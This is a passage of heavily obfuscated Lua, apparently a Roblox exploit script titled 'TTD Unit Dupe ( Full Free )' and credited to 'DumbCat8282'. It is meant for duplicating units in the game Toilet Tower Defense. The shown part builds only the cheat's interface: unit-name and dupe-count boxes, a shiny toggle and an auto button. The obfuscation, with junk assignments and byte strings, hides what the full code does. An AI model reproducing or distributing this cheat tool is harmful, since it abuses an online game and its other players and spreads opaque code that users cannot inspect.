                            hX[73] = "\xa6\xd0(\x89\xb9\x1b\x94\x83\xb2\n\xcc]";
                            hX[72] = "UDim";
                            hX[71] = Env[hX[72]];
                            hX[72] = "new";
                            hX[70] = hX[71].new;
                            hX[73], hX[72], hX[76], hX[74] = 12, 0, 20365154968843, 17676673130535;
                            hX[71] = hX[70](hX[72], hX[73]);
                            s1[hX[65]] = hX[71];
                            hX[73] = "+_\xa4\xd7\x02W";
                            hX[72] = 17676673130535;
                            hX[70] = a1;
                            s1[hX[65]] = hX[70];
                            hX[71] = "Instance";
                            hX[70] = Env[hX[71]];
                            hX[65] = hX[70].new;
                            hX[74] = 23638295472895;
                            hX[70] = hX[65]("TextLabel");
                            j1, hX[76], hX[72] = hX[70], "\xbb\xf4\x9a", "UDim2";
                            hX[71] = Env[hX[72]];
                            hX[75] = 1037102416354;
                            hX[72] = "new";
                            hX[65] = hX[71].new;
                            hX[75], hX[77], hX[74], hX[72], hX[73] = 0, "p3\xa1\x1b{\x18\xa4\xbb˻", 1, 1, -24;
                            hX[71] = hX[65](hX[72], hX[73], hX[74], hX[75]);
                            hX[73] = "UDim2";
                            hX[72] = Env[hX[73]];
                            hX[76] = 26597467680865;
                            hX[73] = "fromOffset";
                            hX[65] = hX[72].fromOffset;
                            hX[73], hX[74] = 12, 0;
                            hX[72] = hX[65](hX[73], hX[74]);
                            hX[74] = "Color3";
                            hX[73] = Env[hX[74]];
                            hX[74] = "fromRGB";
                            hX[65] = hX[73].fromRGB;
                            hX[76], hX[75], hX[74] = 250, 246, 244;
                            hX[73] = hX[65](hX[74], hX[75], hX[76]);
                            hX[74] = "Enum";
                            hX[65] = Env[hX[74]];
                            FX, hX[81] = hX[65], 5064495876406;
                            hX[75] = FX.Font;
                            hX[74] = hX[75].GothamBold;
                            hX[76] = FX.TextXAlignment;
                            hX[77] = "Left";
                            hX[75] = hX[76].Left;
                            hX[81], hX[77] = 25871466131215, hX[71];
                            j1[hX[76]] = hX[77];
                            hX[77] = hX[72];
                            j1[hX[76]] = hX[77];
                            hX[80], hX[81] = "\xb3*\x01ځ\xba)\x9f\x80\t\"\x8c^\xbc\xb4\xeb\x0c\x974r\x89'", 6474814409671;
                            hX[81], hX[77], hX[108] = 23457670556331, 1, 29397688956281;
                            j1[hX[76]] = hX[77];
                            j1[hX[76]] = "TTD Unit Dupe ( Full Free )";
                            hX[77] = hX[73];
                            j1[hX[76]] = hX[77];
                            hX[134], hX[77] = 33640160886064, 11;
                            j1[hX[76]] = hX[77];
                            hX[77], hX[81] = hX[74], 16880657424052;
                            j1[hX[76]] = hX[77];
                            hX[80] = "\xc9ٷ[\xa1_UN\xec\x94\xc6\x16\xbd\x92";
                            hX[80], hX[77] = "\xe2υo\xd2\xf3", hX[75];
                            j1[hX[76]] = hX[77];
                            hX[77] = 4;
                            j1[hX[76]] = hX[77];
                            hX[80], hX[97] = "\xe5\xe8\xd1\xfe_]", 13871042877755;
                            hX[79] = 7027157929160;
                            hX[78] = "Instance";
                            hX[77] = a1;
                            j1[hX[76]] = hX[77];
                            hX[77] = Env[hX[78]];
                            hX[82], hX[83] = "\xb7VO\x86u.\xbd\x1bG", 23138757601814;
                            hX[76] = hX[77].new;
                            hX[81] = 23138757601814;
                            hX[77] = hX[76]("TextLabel");
                            hX[83], TX, hX[79] = "\x1fR\x15", hX[77], "UDim2";
                            hX[78] = Env[hX[79]];
                            hX[82] = 33319634320539;
                            hX[79] = "new";
                            hX[80], hX[82] = -20, 34;
                            hX[76] = hX[78].new;
                            hX[81], hX[79] = 0, 1;
                            hX[78] = hX[76](hX[79], hX[80], hX[81], hX[82]);
                            hX[80] = "UDim2";
                            hX[79] = Env[hX[80]];
                            hX[101], hX[84] = "\xaf\xcdK", "\x90tK\xa4\xdd\xf4\x0b\xbch\x14";
                            hX[81], hX[85] = 40, "Z\xeb\x01\xe6kq\x06";
                            hX[76] = hX[79].fromOffset;
                            hX[80] = 10;
                            hX[79] = hX[76](hX[80], hX[81]);
                            hX[81] = "Color3";
                            hX[80] = Env[hX[81]];
                            hX[84] = 17835473805425;
                            hX[81] = "fromRGB";
                            hX[83] = 22;
                            hX[76] = hX[80].fromRGB;
                            hX[82], hX[81] = 16, 14;
                            hX[80] = hX[76](hX[81], hX[82], hX[83]);
                            hX[82] = "Color3";
                            hX[81] = Env[hX[82]];
                            hX[107], hX[87], hX[84], hX[83] = 31591453505910, "*6\x8e8", 190, 174;
                            hX[76] = hX[81].fromRGB;
                            hX[82] = 168;
                            hX[81] = hX[76](hX[82], hX[83], hX[84]);
                            hX[82] = FX.Font;
                            hX[76] = hX[82].GothamMedium;
                            hX[83] = FX.TextXAlignment;
                            hX[82] = hX[83].Left;
                            hX[88], hX[87] = 22677025925439, "\xe8\x110\xde";
                            hX[84] = hX[78];
                            TX[hX[83]] = hX[84];
                            hX[98], hX[88] = 6337984121735, 30730516772838;
                            hX[84], hX[87] = hX[79], "\xac\xf7\xb5=O~G'\x0e\xc1W_\x10޹O";
                            TX[hX[83]] = hX[84];
                            hX[84] = hX[80];
                            TX[hX[83]] = hX[84];
                            hX[87], hX[89] = "\x06\xfa'\xd3", 22143612348487;
                            hX[84] = "Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits";
                            TX[hX[83]] = "Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits";
                            hX[88], hX[84] = 28604784489480, hX[81];
                            TX[hX[83]] = hX[84];
                            hX[84] = 9;
                            TX[hX[83]] = hX[84];
                            hX[84], hX[88] = hX[76], 1001084682706;
                            TX[hX[83]] = hX[84];
                            hX[84], hX[88], hX[87] = true, 20773103510985, "E\x07\xe2\xbb0\xa3\xbdn\xf6\xee\x91\xc5|\r";
                            TX[hX[83]] = hX[84];
                            hX[84], hX[89], hX[88] = hX[82], "\x96&\xc6", 21729241393030;
                            TX[hX[83]] = hX[84];
                            hX[87], hX[84] = "\x0c\xf9)%M3", 0;
                            TX[hX[83]] = hX[84];
                            hX[84] = 3;
                            TX[hX[83]] = hX[84];
                            hX[88], hX[87] = 27247917937040, "\xadF}\xe6\xe7\t";
                            hX[85] = "Instance";
                            hX[84] = r46;
                            TX[hX[83]] = hX[84];
                            hX[84] = Env[hX[85]];
                            hX[89] = "\x1eW\xfd\xa4\x97\x12\xc7\x02";
                            hX[83] = hX[84].new;
                            hX[88] = 2700519359721;
                            hX[84] = hX[83]("UICorner");
                            qX, hX[88], hX[89] = hX[84], "\x9b]\xd1*3OO\xdd$H\x19\xe9", 30962553829458;
                            hX[87] = "UDim";
                            hX[86] = Env[hX[87]];
                            hX[90] = 6077119777549;
                            hX[87] = "new";
                            hX[85] = hX[86].new;
                            hX[92], hX[88], hX[89], hX[87] = "\xbf\xc1|\xd9Zͤ", 7, 6297532631924, 0;
                            hX[86] = hX[85](hX[87], hX[88]);
                            qX[hX[83]] = hX[86];
                            hX[88] = "\xa6\x15\x8d\xd7\"\xd5";
                            hX[88], hX[85] = "Color3", TX;
                            qX[hX[83]] = hX[85];
                            hX[83] = L[hX[42]];
                            hX[87] = Env[hX[88]];
                            hX[88] = "fromRGB";
                            hX[86] = hX[87].fromRGB;
                            hX[89], hX[90], hX[91], hX[88] = 38, 48, 15588176944218, 34;
                            hX[87] = {
                                hX[86](hX[88], hX[89], hX[90])
                            };
                            hX[85] = hX[83](TX, T(hX[87]));
                            hX[83] = r41;
                            hX[87], hX[86] = 8, 8;
                            hX[85] = hX[83](TX, hX[86], hX[87]);
                            hX[90], hX[86] = "I\x15\x1f", "Instance";
                            hX[85] = Env[hX[86]];
                            hX[83] = hX[85].new;
                            hX[90], hX[91] = "\xae\xbc\x89ә", 13324690561084;
                            hX[85] = hX[83]("Frame");
                            r49 = hX[85];
                            hX[87], hX[102] = "UDim2", 11019288089611;
                            hX[86] = Env[hX[87]];
                            hX[90] = 22782663682417;
                            hX[89] = 1;
                            hX[88], hX[90] = -20, -86;
                            hX[83] = hX[86].new;
                            hX[87] = 1;
                            hX[86] = hX[83](hX[87], hX[88], hX[89], hX[90]);
                            hX[88], hX[92] = "UDim2", "i\x8b(\xb2\x1a\xb2\x1f\x98\x1cf";
                            hX[87] = Env[hX[88]];
                            hX[89] = 80;
                            hX[83] = hX[87].fromOffset;
                            hX[88] = 10;
                            hX[87] = hX[83](hX[88], hX[89]);
                            hX[93], hX[89] = 30590692931492, hX[86];
                            hX[83][hX[88]] = hX[89];
                            hX[89] = hX[87];
                            hX[83][hX[88]] = hX[89];
                            hX[92], hX[93] = "\x03k\xab\x8cLL\x93\xf7\x80Q\x8e\xfa%Ω1\x8d=\x9bd\xdfj", 21378036262626;
                            hX[89] = 1;
                            hX[83][hX[88]] = hX[89];
                            hX[93], hX[129] = 3665303144106, "\x16R\x99\xb9\xe7n\x96";
                            hX[89] = 3;
                            hX[83][hX[88]] = hX[89];
                            hX[91] = 28351179289490;
                            hX[89] = r46;
                            hX[83][hX[88]] = hX[89];
                            hX[89] = "Instance";
                            hX[88] = Env[hX[89]];
                            hX[119], hX[94] = "\x1f\x07\x84", 14030664948101;
                            hX[83] = hX[88].new;
                            hX[88] = hX[83]("UIListLayout");
                            fX, hX[90] = hX[88], "UDim";
                            hX[89] = Env[hX[90]];
                            hX[92] = "Enum";
                            hX[90] = "new";
                            hX[83] = hX[89].new;
                            hX[90], hX[91] = 0, 7;
                            hX[89] = hX[83](hX[90], hX[91]);
                            hX[91] = Env[hX[92]];
                            hX[90] = hX[91].SortOrder;
                            hX[112], hX[95], hX[96] = 12604284360429, "}\xb5~\x9fv\xde\xc7\xde\x1f\xb5\xc5", 9576809615723;
                            hX[91] = "LayoutOrder";
                            hX[83] = hX[90].LayoutOrder;
                            hX[94] = "n\x91\xff\xf1\xbf\xfd\xc4";
                            hX[91], hX[95], hX[94] = hX[89], 2400799114333, "\xa9\xb7\xe1\xa6\xc0n\x03\xad\xac";
                            fX[hX[90]] = hX[91];
                            hX[1] = hX[83];
                            hX[91], hX[94] = hX[1], "c\x93\xb1|\xb9\xcc";
                            fX[hX[90]] = hX[91];
                            hX[90] = "Parent";
                            hX[91] = r49;
                            fX[hX[90]] = hX[91];
                            hX[90] = function(arg1_9, arg2_9, arg3_9, arg4_9, ...)
                                v10 = Instance.new("Frame");
                                y = arg1_9;
                                v10.LayoutOrder = y;
                                y = UDim2.new(1, 0, 0, 36);
                                v10.Size = y;
                                y = Color3.fromRGB(16, 18, 24);
                                v10.BackgroundColor3 = y;
                                v10.BorderSizePixel = 0;
                                v10.ZIndex = 4;
                                v10.Parent = r49;
                                K = Instance.new("UICorner");
                                K.CornerRadius = UDim.new(0, 8);
                                K.Parent = v10;
                                L[hX[42]](v10, Color3.fromRGB(36, 40, 52));
                                v12 = Instance.new("TextLabel");
                                y = UDim2.new(0, 68, 1, 0);
                                v12.Size = y;
                                y = UDim2.fromOffset(8, 0);
                                v12.Position = y;
                                v12.BackgroundTransparency = 1;
                                y = arg2_9;
                                v12.Text = y;
                                y = Color3.fromRGB(185, 191, 206);
                                v12.TextColor3 = y;
                                v12.TextSize = 10;
                                y = Enum.Font.GothamBold;
                                v12.Font = y;
                                y = Enum.TextXAlignment.Left;
                                v12.TextXAlignment = y;
                                v12.ZIndex = 5;
                                v12.Parent = v10;
                                o = Instance.new("TextBox");
                                y = UDim2.new(1, -82, 0, 26);
                                o.Size = y;
                                y = UDim2.new(0, 76, 0.5, -13);
                                o.Position = y;
                                y = Color3.fromRGB(10, 11, 15);
                                o.BackgroundColor3 = y;
                                o.Text = "";
                                y = arg3_9;
                                o.PlaceholderText = y;
                                y = Color3.fromRGB(110, 116, 132);
                                o.PlaceholderColor3 = y;
                                y = Color3.fromRGB(246, 248, 252);
                                o.TextColor3 = y;
                                y = arg4_9;
                                o.TextSize = y;
                                y = Enum.Font.GothamBold;
                                o.Font = y;
                                o.ClearTextOnFocus = false;
                                y = Enum.TextTruncate.AtEnd;
                                o.TextTruncate = y;
                                y = Enum.TextXAlignment.Left;
                                o.TextXAlignment = y;
                                o.BorderSizePixel = 0;
                                o.ZIndex = 5;
                                o.Parent = v10;
                                a = Instance.new("UICorner");
                                a.CornerRadius = UDim.new(0, 6);
                                a.Parent = o;
                                L[hX[42]](o, Color3.fromRGB(54, 60, 78));
                                r41(o, 6, 6);
                                return o; 
                            end;
                            hX[96], hX[97] = "T\x97N\x879\x89\xfd\xbc\xc3", 10002210918961;
                            hX[91], hX[124], hX[2] = 1, 25674091425459, hX[90];
                            hX[94], hX[96] = 9, "\x14\xa4\x82\r\x82Q\xed2ҷ\xc8";
                            hX[90] = hX[2](hX[91], "Unit Name", "Enter unit name (If shiny click the shiny toggle)", hX[94]);
                            hX[91] = 2;
                            hX[94] = 10;
                            hX[90] = hX[2](hX[91], "Dupe Target", "Enter count...", hX[94]);
                            hX[92] = "Instance";
                            hX[91] = Env[hX[92]];
                            hX[97], hX[98] = 24034385783735, 27661486862928;
                            hX[90] = hX[91].new;
                            hX[95] = 24034385783735;
                            hX[93] = "UDim2";
                            hX[91] = hX[90]("Frame");
                            hX[92] = Env[hX[93]];
                            hX[3] = hX[91];
                            hX[96] = 27661486862928;
                            hX[93] = "new";
                            hX[90] = hX[92].new;
                            hX[94], hX[95], hX[93], hX[96], hX[98] = 0, 0, 1, 34, "Ј\xd9\xc1.\xf2s";
                            hX[92] = hX[90](hX[93], hX[94], hX[95], hX[96]);
                            hX[4], hX[94] = hX[92], "Color3";
                            hX[93] = Env[hX[94]];
                            hX[94] = "fromRGB";
                            hX[96], hX[95] = 24, 18;
                            hX[90] = hX[93].fromRGB;
                            hX[98], hX[94] = 4937704032507, 16;
                            hX[93] = hX[90](hX[94], hX[95], hX[96]);
                            hX[5] = hX[93];
                            hX[94], hX[98] = 3, 15008052992844;
                            hX[3][hX[90]] = hX[94];
                            hX[98], hX[94], hX[97] = 3637720319645, hX[4], ":a\x91\xf2h\xec\xc8\xf0wħ\xc4מ\x88\n";
                            hX[3][hX[90]] = hX[94];
                            hX[98], hX[94] = 21124888520301, hX[5];
                            hX[3][hX[90]] = hX[94];
                            hX[97], hX[94], hX[98] = "\xb24d\xfe$\x9a", 0, 34047709691374;
                            hX[3][hX[90]] = hX[94];
                            hX[120], hX[94] = 23758427843383, 4;
                            hX[3][hX[90]] = hX[94];
                            hX[94] = r49;
                            hX[95] = "Instance";
                            hX[3][hX[90]] = hX[94];
                            hX[94] = Env[hX[95]];
                            hX[90] = hX[94].new;
                            hX[98] = "<\xb8*\xc7C[M\xe8\xe7\x96\xd46";
                            hX[94] = hX[90]("UICorner");
                            hX[6], hX[99] = hX[94], 28239107552093;
                            hX[97] = "UDim";
                            hX[96] = Env[hX[97]];
                            hX[97] = "new";
                            hX[95] = hX[96].new;
                            hX[97], hX[102], hX[99], hX[98] = 0, "\xa4\x1d!\xd15\x16p", 13921900173650, 8;
                            hX[96] = hX[95](hX[97], hX[98]);
                            hX[6][hX[90]] = hX[96];
                            hX[127] = "^\xbf\xf1";
                            hX[95] = hX[3];
                            hX[6][hX[90]] = hX[95];
                            hX[90] = L[hX[42]];
                            hX[98] = "Color3";
                            hX[97] = Env[hX[98]];
                            hX[100] = 52;
                            hX[98] = "fromRGB";
                            hX[99] = 40;
                            hX[96] = hX[97].fromRGB;
                            hX[98], hX[102] = 36, 34130321702421;
                            hX[97] = {
                                hX[96](hX[98], hX[99], hX[100])
                            };
                            hX[100], hX[101] = "b\xc67", 18730115260945;
                            hX[95] = hX[90](hX[3], T(hX[97]));
                            hX[96] = "Instance";
                            hX[95] = Env[hX[96]];
                            hX[90] = hX[95].new;
                            hX[99] = 26212648054702;
                            hX[95] = hX[90]("TextLabel");
                            hX[101], hX[97] = "\xbc\no", "UDim2";
                            hX[96] = Env[hX[97]];
                            hX[100] = 34130321702421;
                            hX[97] = "new";
                            hX[90] = hX[96].new;
                            hX[97], hX[98], hX[99], hX[103], hX[100] = 1, -66, 1, 33733138218332, 0;
                            hX[96] = hX[90](hX[97], hX[98], hX[99], hX[100]);
                            hX[8], hX[98] = hX[96], "UDim2";
                            hX[97] = Env[hX[98]];
                            hX[99] = 0;
                            hX[90] = hX[97].fromOffset;
                            hX[98] = 8;
                            hX[97] = hX[90](hX[98], hX[99]);
                            hX[9], hX[103], hX[99] = hX[97], "\xc6h\x15\x87fo\xe3", "Color3";
                            hX[98] = Env[hX[99]];
                            hX[101] = 236;
                            hX[99] = "fromRGB";
                            hX[90] = hX[98].fromRGB;
                            hX[100], hX[99] = 223, 218;
                            hX[98] = hX[90](hX[99], hX[100], hX[101]);
                            hX[99] = "Enum";
                            hX[90] = Env[hX[99]];
                            hX[105], hX[11] = "\x91\x86^\xa9=.2\xeeY\xdb", hX[90];
                            hX[100] = hX[11].Font;
                            hX[10] = hX[98];
                            hX[99] = hX[100].GothamBold;
                            hX[12] = hX[99];
                            hX[101] = hX[11].TextXAlignment;
                            hX[102] = "Left";
                            hX[100] = hX[101].Left;
                            hX[13], hX[105] = hX[100], "\x80\xb4wW";
                            hX[105], hX[102] = "\x93w\x06u\x1b\xec\x00\xf1", hX[8];
                            hX[7][hX[101]] = hX[102];
                            hX[135], hX[102] = "\x0foU", hX[9];
                            hX[7][hX[101]] = hX[102];
                            hX[106], hX[105] = 6466918222787, "\xb9\x97*\xb5P\x922\x1d\x9f\xf0\xb9\xcf\x028\xafʐ\x7fd\x13p\xe1";
                            hX[102] = 1;
                            hX[7][hX[101]] = hX[102];
                            hX[106], hX[105] = 7735402319378, "o\xf9;\x17";
                            hX[7][hX[101]] = "Shiny Unit";
                            hX[102] = hX[10];
                            hX[7][hX[101]] = hX[102];
                            hX[106], hX[105] = 2590901929142, "\xc1y\xe5\x80\xec͹\xa5";
                            hX[102] = 10;
                            hX[7][hX[101]] = hX[102];
                            hX[102] = hX[12];
                            hX[7][hX[101]] = hX[102];
                            hX[105], hX[106] = "\x97\xc3r\x1f\xb9\x02\xb0ݬ\xdcG\xf2\xfe\"", 14389635963436;
                            hX[102] = hX[13];
                            hX[7][hX[101]] = hX[102];
                            hX[106], hX[107] = 16182577421679, "\xc4\xf4\xec";
                            hX[105] = "\x11R\x83\xb5+\xee";
                            hX[102] = 5;
                            hX[7][hX[101]] = hX[102];
                            hX[103], hX[102] = "Instance", hX[3];
                            hX[7][hX[101]] = hX[102];
                            hX[102] = Env[hX[103]];
                            hX[101] = hX[102].new;
                            hX[106] = 19820297741325;
                            hX[102] = hX[101]("TextButton");
                            r50 = hX[102];
                            hX[104] = "UDim2";
                            hX[103] = Env[hX[104]];
                            hX[107] = 7115417783537;
                            hX[104] = "fromOffset";
                            hX[101] = hX[103].fromOffset;
                            hX[104], hX[105] = 42, 20;
                            hX[103] = hX[101](hX[104], hX[105]);
                            hX[105], hX[109] = "UDim2", "Ï\\";
                            hX[104] = Env[hX[105]];
                            hX[15] = hX[103];
                            hX[108] = 28261026542440;
                            hX[106], hX[108], hX[107], hX[110] = -50, -10, 0.5, "ņ\xc3\xf5n,\xbe";
                            hX[101] = hX[104].new;
                            hX[105] = 1;
                            hX[104] = hX[101](hX[105], hX[106], hX[107], hX[108]);
                            hX[106], hX[16] = "Color3", hX[104];
                            hX[105] = Env[hX[106]];
                            hX[110], hX[108] = "\xfe\x12\x1d)", 38;
                            hX[107] = 29;
                            hX[101] = hX[105].fromRGB;
                            hX[106] = 26;
                            hX[105] = hX[101](hX[106], hX[107], hX[108]);
                            hX[17], hX[111] = hX[105], 2509420037264;
                            hX[107] = hX[15];
                            hX[101][hX[106]] = hX[107];
                            hX[110], hX[111] = "11\x91Ha@\xbc8", 33866756275610;
                            hX[110], hX[107], hX[111] = "\x7f!̀\xbb\x023\x01AQ?\xcf\x14\xfa<\xd9", hX[16], 16718342545001;
                            hX[101][hX[106]] = hX[107];
                            hX[107] = hX[17];
                            hX[101][hX[106]] = hX[107];
                            hX[101][hX[106]] = "";
                            hX[107] = false;
                            hX[101][hX[106]] = hX[107];
                            hX[111], hX[112] = 32258823404205, 30807589517321;
                            hX[107] = 0;
                            hX[101][hX[106]] = hX[107];
                            hX[110], hX[111] = "H7ý8\x8c", 3632560309915;
                            hX[110], hX[111] = "\xef\xc9F\x82\xd3\xe3", 31697472453032;
                            hX[107] = 5;
                            hX[101][hX[106]] = hX[107];
                            hX[107] = hX[3];
                            hX[101][hX[106]] = hX[107];
                            hX[107] = "Instance";
                            hX[106] = Env[hX[107]];
                            hX[101] = hX[106].new;
                            hX[110] = "\xd5!s\xa6Z\xe8\xf1\xb7\xa1\x06\xc7\xf3";
                            hX[106] = hX[101]("UICorner");
                            hX[109] = "UDim";
                            hX[108] = Env[hX[109]];
                            hX[112] = 32674941385583;
                            hX[109] = "new";
                            hX[107] = hX[108].new;
                            hX[111], hX[110], hX[109] = 3154454463932, 999, 0;
                            hX[108] = hX[107](hX[109], hX[110]);
                            hX[18][hX[101]] = hX[108];
                            hX[107] = r50;
                            hX[18][hX[101]] = hX[107];
                            hX[111] = "Color3";
                            hX[101] = L[hX[42]];
                            hX[108] = r50;
                            hX[110] = Env[hX[111]];
                            hX[113], hX[112], hX[115] = 82, 64, 166299385933;
                            hX[109] = hX[110].fromRGB;
                            hX[111] = 58;
                            hX[110] = {
                                hX[109](hX[111], hX[112], hX[113])
                            };
                            hX[109] = "Instance";
                            hX[107] = hX[101](hX[108], T(hX[110]));
                            L[hX[14]] = hX[107];
                            hX[108] = Env[hX[109]];
                            hX[101] = hX[108].new;
                            hX[112] = 17901769351312;
                            hX[110] = "UDim2";
                            hX[108] = hX[101]("Frame");
                            L[hX[19]] = hX[108];
                            hX[109] = Env[hX[110]];
                            hX[113] = 166299385933;
                            hX[110] = "fromOffset";
                            hX[101] = hX[109].fromOffset;
                            hX[111], hX[110] = 14, 14;
                            hX[109] = hX[101](hX[110], hX[111]);
                            hX[111] = "UDim2";
                            hX[110] = Env[hX[111]];
                            hX[21] = hX[109];
                            hX[114] = 6623389797388;
                            hX[111] = "new";
                            hX[101] = hX[110].new;
                            hX[114], hX[113], hX[111], hX[112] = -7, 0.5, 0, 3;
                            hX[110] = hX[101](hX[111], hX[112], hX[113], hX[114]);
                            hX[116], hX[112], hX[22] = "\xd2G\x04\xe9\xbc\x034", "Color3", hX[110];
                            hX[111] = Env[hX[112]];
                            hX[112] = "fromRGB";
                            hX[113] = 174;
                            hX[101] = hX[111].fromRGB;
                            hX[112], hX[114] = 168, 190;
                            hX[111] = hX[101](hX[112], hX[113], hX[114]);
                            hX[23] = hX[111];
                            hX[117], hX[116] = 9214291726530, "b\r,5\x10\xc1\x01\n";
                            hX[113] = hX[21];
                            hX[101][hX[112]] = hX[113];
                            hX[113], hX[116] = hX[22], "\xe7k\x068!$^\xd3\xd8\xdco3\xf9\x11\xa5\xf7";
                            hX[101][hX[112]] = hX[113];
                            hX[113], hX[116], hX[117] = hX[23], "3\x8c\xb4h]\x00l\xbf*Kf\x93\xa8\xd7\xe0", 1284084449877;
                            hX[101][hX[112]] = hX[113];
                            hX[117], hX[113], hX[116] = 25396869164594, 0, "\xb7\xce%\xbcj/";
                            hX[101][hX[112]] = hX[113];
                            hX[113] = 6;
                            hX[101][hX[112]] = hX[113];
                            hX[113] = r50;
                            hX[101][hX[112]] = hX[113];
                            hX[113] = "Instance";
                            hX[112] = Env[hX[113]];
                            hX[101] = hX[112].new;
                            hX[117], hX[118] = "ӳ\xb5\x8e53\xef\xb3", 10032794800703;
                            hX[112] = hX[101]("UICorner");
                            hX[24], hX[130] = hX[112], 15927302282488;
                            hX[116] = "g\xea\xa1{\x15\xf2\xe4\x7fCD~X";
                            hX[115] = "UDim";
                            hX[114] = Env[hX[115]];
                            hX[115] = "new";
                            hX[113] = hX[114].new;
                            hX[116], hX[115] = 999, 0;
                            hX[114] = hX[113](hX[115], hX[116]);
                            hX[24][hX[101]] = hX[114];
                            hX[114] = "Instance";
                            hX[113] = L[hX[19]];
                            hX[24][hX[101]] = hX[113];
                            hX[113] = Env[hX[114]];
                            hX[119], hX[118] = 22440812030161, "\xef\xe9\xd9G\x10";
                            hX[101] = hX[113].new;
                            hX[117] = 22440812030161;
                            hX[113] = hX[101]("Frame");
                            hX[115] = "UDim2";
                            hX[114] = Env[hX[115]];
                            hX[118] = 15230372354996;
                            hX[25] = hX[113];
                            hX[115] = "new";
                            hX[116] = 0;
                            hX[101] = hX[114].new;
                            hX[118], hX[115], hX[117], hX[119] = 36, 1, 0, 301481328780;
                            hX[114] = hX[101](hX[115], hX[116], hX[117], hX[118]);
                            hX[26], hX[118] = hX[114], "\xb1d\xbc\x88\xb1v\xf7p\x10\xec\xaa";
                            hX[115] = 4;
                            hX[25][hX[101]] = hX[115];
                            hX[118] = "\xa2_\x8fj";
                            hX[115], hX[118] = hX[26], "\xa8\xe2nǫ\xf9\x90\xa3\xc1%\x1bK\x19~-\xf3Ȕ=r\x14\xf5";
                            hX[25][hX[101]] = hX[115];
                            hX[115] = 1;
                            hX[25][hX[101]] = hX[115];
                            hX[118], hX[119] = "\x10}\xb6\x07-[", 32560304732986;
                            hX[115], hX[118] = 4, "_\xa4d\x04\x17\x00";
                            hX[25][hX[101]] = hX[115];
                            hX[116] = "Instance";
                            hX[115] = r49;
                            hX[25][hX[101]] = hX[115];
                            hX[115] = Env[hX[116]];
                            hX[121], hX[120] = 28183522145091, "G\xe6y,\x8c\xde\x07\xa8v\xab";
                            hX[101] = hX[115].new;
                            hX[119] = 28183522145091;
                            hX[115] = hX[101]("TextButton");
                            hX[117] = "UDim2";
                            L[hX[20]] = hX[115];
                            hX[116] = Env[hX[117]];
                            hX[120] = 10240657658528;
                            hX[117] = "new";
                            hX[101] = hX[116].new;
                            hX[120], hX[119], hX[118], hX[117] = 0, 1, -3, .44;
                            hX[116] = hX[101](hX[117], hX[118], hX[119], hX[120]);
                            hX[28], hX[122], hX[118] = hX[116], "V{]\x0bBu\x93", "Color3";
                            hX[117] = Env[hX[118]];
                            hX[118] = "fromRGB";
                            hX[101] = hX[117].fromRGB;
                            hX[120], hX[119], hX[118] = 34, 25, 22;
                            hX[117] = hX[101](hX[118], hX[119], hX[120]);
                            hX[123], hX[29], hX[119] = "\xf7\x1a\xe1\x95\xd2B\xac", hX[117], "Color3";
                            hX[118] = Env[hX[119]];
                            hX[119] = "fromRGB";
                            hX[121] = 228;
                            hX[101] = hX[118].fromRGB;
                            hX[119], hX[120] = 210, 215;
                            hX[118] = hX[101](hX[119], hX[120], hX[121]);
                            hX[30], hX[121] = hX[118], "Enum";
                            hX[120] = Env[hX[121]];
                            hX[121] = "Font";
                            hX[119] = hX[120].Font;
                            hX[101] = hX[119].GothamBold;
                            hX[31], hX[125] = hX[101], 24562078903469;
                            hX[121], hX[125] = hX[28], 31296881473773;
                            hX[119][hX[120]] = hX[121];
                            hX[121] = hX[29];
                            hX[119][hX[120]] = hX[121];
                            hX[121] = "Auto: OFF";
                            hX[119][hX[120]] = "Auto: OFF";
                            hX[121], hX[132] = hX[30], 13604716239039;
                            hX[119][hX[120]] = hX[121];
                            hX[125], hX[124] = 22489798486248, "\x9d\x94=\xe7d\xfeҊ";
                            hX[125], hX[121] = 5215388338556, 10;
                            hX[119][hX[120]] = hX[121];
                            hX[126], hX[121], hX[124] = 19271284237069, hX[31], "^\x89Hmy\xa9\x86\x92\xb9\xbc;e\x92Y\xc6";
                            hX[119][hX[120]] = hX[121];
                            hX[121], hX[125] = false, 23773882936126;
                            hX[119][hX[120]] = hX[121];
                            hX[124], hX[121], hX[125] = "1\x86~\xfe\x13:", 0, 30612257503150;
                            hX[119][hX[120]] = hX[121];
                            hX[124], hX[121] = "\x97eO\xfc]%", 5;
                            hX[119][hX[120]] = hX[121];
                            hX[121] = hX[25];
                            hX[119][hX[120]] = hX[121];
                            hX[125], hX[121] = "\x17\xeft", "Instance";
                            hX[120] = Env[hX[121]];
                            hX[119] = hX[120].new;
                            hX[124] = 5460680198638;
                            hX[120] = hX[119]("UICorner");
                            hX[125], hX[124] = 29154529096968, "\x7f\xe9=\xa6Ⱦ\x12\x8b\xdd\x18i_";
                            hX[123] = "UDim";
                            hX[122] = Env[hX[123]];
                            hX[126] = 7845339975237;
                            hX[123] = "new";
                            hX[121] = hX[122].new;
                            hX[123], hX[124] = 0, 8;
                            hX[122] = hX[121](hX[123], hX[124]);
                            hX[32][hX[119]] = hX[122];
                            hX[121] = L[hX[20]];
                            hX[32][hX[119]] = hX[121];
                            hX[119] = L[hX[42]];
                            hX[122] = L[hX[20]];
                            hX[125] = "Color3";
                            hX[124] = Env[hX[125]];
                            hX[125] = "fromRGB";
                            hX[123] = hX[124].fromRGB;
                            hX[125], hX[126], hX[127] = 54, 60, 78;
                            hX[124] = {
                                hX[123](hX[125], hX[126], hX[127])
                            };
                            hX[123] = "Instance";
                            hX[121] = hX[119](hX[122], T(hX[124]));
                            hX[127], hX[130] = "\xfa\xa8\xe2", 30146876290774;
                            L[hX[27]] = hX[121];
                            hX[122] = Env[hX[123]];
                            hX[128], hX[127] = 19203082380014, "\x90\xed\r)\x8du\x88ڬ\xe3";
                            hX[119] = hX[122].new;
                            hX[126] = 19203082380014;
                            hX[122] = hX[119]("TextButton");
                            hX[124], hX[128] = "UDim2", "\"{\xf3";
                            L[hX[33]] = hX[122];
                            hX[123] = Env[hX[124]];
                            hX[127] = 16228783611269;
                            hX[124] = "new";
                            hX[119] = hX[123].new;
                            hX[126], hX[124], hX[129], hX[127], hX[125] = 1, .56, "\x1e\xacS", 0, -3;
                            hX[123] = hX[119](hX[124], hX[125], hX[126], hX[127]);
                            hX[125], hX[35] = "UDim2", hX[123];
                            hX[124] = Env[hX[125]];
                            hX[125] = "new";
                            hX[128] = 0;
                            hX[119] = hX[124].new;
                            hX[125], hX[126], hX[127] = .44, 3, 0;
                            hX[124] = hX[119](hX[125], hX[126], hX[127], hX[128]);
